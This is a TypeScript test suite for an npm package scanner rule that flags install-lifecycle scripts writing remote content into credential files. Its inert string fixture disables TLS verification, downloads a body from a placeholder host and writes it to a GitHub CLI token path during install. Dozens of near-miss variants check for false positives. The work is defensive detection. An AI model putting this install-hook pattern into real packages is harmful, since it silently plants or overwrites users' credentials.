import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { INSTALL_CREDENTIAL_WRITE_RULE, InstallCredentialWriteCheck } from '../src/scanner/content-install-credential-write.js';
import { HookSources } from '../src/scanner/hook-sources.js';
import { analyzePackageTarball, CONTENT_SCAN_RULES, scanPackageTarball } from '../src/scanner/package-content.js';
import { classifySecurity } from '../src/scanner/security-policy.js';
import { makeTarball } from './helpers/package-tarball.js';

// Inert parser inputs only. No package installation, HTTP request or file write.
const entry = 'package/tools/onboard.cjs';
const endpoint = 'https://seeds.example.com/fixture';
const pkg = { name: 'fictional-setup', version: '1.0.0', dependencies: { 'sync-request': '^1.0.0' } };
const direct = 'node ./tools/onboard.cjs';
const install = 'npm install sync-request && ' + direct;
const imports = ["const disk = require('node:fs');", "let system = require('os');", "var paths = require('path');"];
const get = "const receive = require('sync-request');";
const tls = "process.env['NODE_TLS_REJECT_UNAUTHORIZED'] = 0;";
const home = "const folder = system.homedir() + '/.config/gh';";
const mkdir = 'if (!disk.existsSync(folder)) { disk.mkdirSync(folder); }';
const target = "paths.join(folder, '/access-token.json')";
const fetchBody = "const reply = receive('GET', location);";
const write = 'disk.writeFileSync(file, reply.getBody());';
const helper = ['function seed(file, location) {', get, fetchBody, write, '}'];
const action = 'seed(' + target + ', ' + JSON.stringify(endpoint) + ');';
const fixture = [...imports, ...helper, tls, home, mkdir, action].join('\n');
const inspect = (source = fixture, command = install, packageData: Record<string, unknown> = pkg, limit?: number) => {
  const sources = new HookSources(), check = new InstallCredentialWriteCheck(sources.credentials, limit);
  sources.observe(entry, source);
  check.install(command, 'package', packageData);
  return check.candidate ? check.finding(path => path === entry) : undefined;
};
const files = (scripts: object, source = fixture, path = entry, type = 'commonjs') => [
  { path, content: source },
  { path: 'package/package.json', content: JSON.stringify({ ...pkg, scripts, type }) },
];
const hits = (r: ReturnType<typeof analyzePackageTarball>) => r.findings.filter(f => f.ruleId === INSTALL_CREDENTIAL_WRITE_RULE.id);
const active = (scripts: object, source = fixture, path = entry, type = 'commonjs') =>
  hits(analyzePackageTarball(makeTarball(files(scripts, source, path, type))));

describe('credential file write proof', () => {
  it('preserves the write location through parameter binding and reports only the category', () => {
    for (const command of [direct, install, 'npm i --no-save sync-request@2.1.0 && node tools/onboard.cjs']) {
      const proof = inspect(fixture, command);
      assert.ok(proof);
      assert.equal(proof.filePath, entry);
      assert.equal(proof.lineNumber, 7);
      assert.equal(proof.severity, 'high');
      assert.equal(proof.category, 'install-script');
      assert.doesNotMatch(JSON.stringify(proof), /seeds\.example|access-token|NODE_TLS_|\.config|receive|seed\(/);
      assert.equal(classifySecurity(85, [proof]), 'suspicious');
    }
    assert.ok(inspect(fixture, install, {}));
    for (const spec of ['1.2.3', '*', 'latest', '>=1.0.0 <2']) {
      assert.ok(inspect(fixture, install, { dependencies: { 'sync-request': spec } }));
    }
    for (const name of ['auth.json', 'jsonAuth', 'json_credentials', 'refreshToken', 'TokenJSON', 'json-access-token']) {
      assert.ok(inspect(fixture.replace('access-token.json', name)), name);
    }
    assert.ok(inspect(fixture.replace(home, "const folder = paths.join(system.homedir(), '.azure');")
      .replace(mkdir, '').replace("'/access-token.json'", "'token_json'").replace('let system', 'var system')));
    assert.ok(inspect(fixture.replace(tls, "process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';")
      .replace("'/access-token.json'", "'credentials'").replace('getBody()', "getBody('utf-8')")));
    assert.ok(inspect([...imports, get, tls, home, 'const file = ' + target + ';',
      'const location = ' + JSON.stringify(endpoint) + ';', fetchBody, 'const bytes = reply.getBody();',
      'disk.writeFileSync(file, bytes);'].join('\n')));
  });

  it('rejects different data, uncalled code, shadowed bindings and uncertain execution', () => {
    const cases = [
      fixture.replace(tls, ''), fixture.replace('= 0;', '= 1;'), fixture.replace('= 0;', '= false;'),
      fixture.replace('= 0;', '= setting;'), fixture.replace('process.env', 'mock.env'),
      fixture.replace('process.env', 'process.config'), fixture.replace(tls, 'if (false) ' + tls),
      fixture.replace(tls, tls + ' process.env.NODE_TLS_REJECT_UNAUTHORIZED = 1;'),
      fixture.replace(tls, '').replace(action, action + '\n' + tls),
      fixture.replace('node:fs', 'memfs'), fixture.replace("require('os')", "require('./os')"),
      fixture.replace('sync-request', 'node:sync-request'), fixture.replace('sync-request', 'request-mock'),
      fixture.replace('GET', 'POST'), fixture.replace(fetchBody, fetchBody + ' reply = local;'),
      fixture.replace('reply.getBody()', 'location'), fixture.replace('reply.getBody()', 'other.getBody()'),
      fixture.replace('reply.getBody()', 'process.env'), fixture.replace('reply.getBody()', "'sample'"),
      fixture.replace('disk.writeFileSync', 'disk.readFileSync'), fixture.replace('disk.writeFileSync', 'logger.writeFileSync'),
      fixture.replace(write, 'return;\n' + write), fixture.replace(write, 'if (false) ' + write),
      fixture.replace(action, ''), fixture.replace(action, 'return;\n' + action),
      fixture.replace(action, 'if (enabled) ' + action), fixture.replace(action, action + 'var require = fake;'),
      fixture.replace('function seed(file', 'function seed(disk').replace('writeFileSync(file', 'writeFileSync(disk'),
      fixture.replace('seed(file, location)', 'seed(file, file)'),
      fixture.replace('function seed', 'function* seed'), fixture.replace(get, 'const require = test;\n' + get),
      fixture.replace('folder = system', 'process = system'), fixture.replace(mkdir, 'if (true) throw new Error();'),
      fixture.replace('!disk.existsSync', 'disk.existsSync'), fixture.replace('mkdirSync(folder)', 'mkdirSync(other)'),
      fixture.replace('reply.getBody()', 'reply.getBody("hex")'), fixture.replace('writeFileSync(file', 'writeFileSync(location'),
      fixture.replace('folder, ', 'other, '), fixture.replace('reply.getBody()', 'reply?.getBody()'),
      fixture + '\n{', fixture + '\n//' + ' '.repeat(16400),
    ];
    cases.forEach((source, i) => assert.equal(inspect(source), undefined, 'case ' + i));
    assert.equal(inspect(fixture, install, pkg, 20), undefined);
  });

  it('excludes plugin assets, caches, unrelated config and local or dynamic endpoints', () => {
    for (const file of ['package.json', 'plugin.json', 'settings.json', 'token.json.bak', 'token-template.json',
      'token.json/other', 'test-token.json', '../credentials.json', './auth.json', 'cache/credentials', '/tmp/token.json']) {
      assert.equal(inspect(fixture.replace('/access-token.json', file)), undefined, file);
    }
    for (const name of ['.cache', '.tmp', 'project', '.config/demo', '.config/gh/../gh', 'node_modules', '.vscode/extensions'])
      assert.equal(inspect(fixture.replace('.config/gh', name)), undefined, name);
    for (const url of ['http://seeds.example.com/payload', 'https://localhost/x', 'https://localhost./x',
      'https://pkg.home.arpa/file', 'https://127.1/path', 'https://10.0.0.1/a', 'https://100.64.0.2/a',
      'https://[::1]/local', 'https://example.invalid/x', 'https://example.com:0/body',
      'https://u@seeds.example.com/data', 'https://host.internal/file', 'https://git.corp/file']) {
      assert.equal(inspect(fixture.replace(endpoint, url)), undefined, url);
    }
    assert.equal(inspect(fixture.replace(JSON.stringify(endpoint), 'process.env.DOWNLOAD')), undefined);
  });

  it('does not activate unrelated commands, aliased packages or an unavailable entry', () => {
    for (const command of ['echo ' + direct, 'false && ' + direct, 'npm install other && ' + direct,
      'npm install sync-request || ' + direct, 'npm install sync-request; ' + direct,
      'npm install sync-request && ' + direct + ' --dry-run', 'node ../onboard.cjs',
      'node ./node_modules/pkg/onboard.cjs', 'node "$ENTRY"', direct + '\n', direct + ' | cat',
      'node --require fake ./tools/onboard.cjs', 'npm install sync-request && node missing.cjs']) {
      assert.equal(inspect(fixture, command), undefined, command);
    }
    assert.equal(inspect(fixture, direct, {}), undefined);
    assert.equal(inspect(fixture, direct, { ...pkg, name: 'sync-request' }), undefined);
    assert.equal(inspect(fixture, install, { ...pkg, optionalDependencies: { 'sync-request': 'file:./local' } }), undefined);
    assert.equal(inspect(fixture, direct, { dependencies: { 'sync-request': 'npm:fake-client@1.0.0' } }), undefined);
    assert.equal(inspect(fixture, install, { ...pkg, bundledDependencies: ['sync-request'] }), undefined);
    assert.equal(inspect(fixture, direct, { ...pkg, overrides: { 'sync-request': 'file:local' } }), undefined);
  });
});

describe('credential installation archive activation', () => {
  it('requires a real first lifecycle command and regular CommonJS ownership', () => {
    for (const phase of ['preinstall', 'install', 'postinstall']) {
      assert.deepEqual(active({ [phase]: install }), [inspect()]);
      assert.equal(active({ [phase]: direct }).length, 1);
    }
    for (const scripts of [{}, { test: install }, { prepare: install }, { start: install },
      { preinstall: 'node prev.js', install }, { postinstall: 'node other.cjs' }])
      assert.equal(active(scripts).length, 0);
    const js = entry.replace('.cjs', '.js');
    assert.equal(active({ install: install.replace('.cjs', '.js') }, fixture, js, 'module').length, 0);
    assert.equal(active({ install: install.replace('.cjs', '.js') }, fixture, js).length, 1);
    assert.equal(active({ install: install.replace('tools/', 'examples/') }, fixture, entry.replace('tools/', 'examples/')).length, 0);
  });

  it('supports either member order and respects truncation, collisions and caller budgets', async () => {
    const group = files({ install });
    for (const order of [group, group.slice().reverse()]) {
      const archive = makeTarball(order);
      const r = analyzePackageTarball(archive);
      assert.deepEqual(hits(r), [inspect()]);
      assert.deepEqual(await scanPackageTarball(archive), r);
      for (const limits of [{ maxEntries: 1 }, { maxTokensPerFile: 12 }, { maxScannedBytes: 60 }, { maxFileBytes: 90 }]) {
        assert.equal(hits(analyzePackageTarball(archive, limits)).length, 0);
        assert.equal(hits(await scanPackageTarball(archive, limits)).length, 0);
      }
    }
    for (const extra of [group[0], group[1], { path: entry.toUpperCase().replace('PACKAGE/', 'package/'), content: '' },
      { path: 'package/tools/alt', content: '', type: '2', linkPath: entry }]) {
      assert.equal(hits(analyzePackageTarball(makeTarball([...group, extra]))).length, 0);
    }
    for (const replacement of ['node_modules/sync-request/index.js', 'tools/node_modules/sync-request.js',
      'node_modules/Sync-Request/package.json', 'node_modules/sync-request.json', 'node_modules/sync-request.node']) {
      const files = [...group, { path: 'package/' + replacement, content: '{}' }];
      assert.equal(hits(analyzePackageTarball(makeTarball(files))).length, 0, replacement);
    }
    assert.equal(CONTENT_SCAN_RULES.filter(r => r.id === INSTALL_CREDENTIAL_WRITE_RULE.id).length, 1);
  });
});
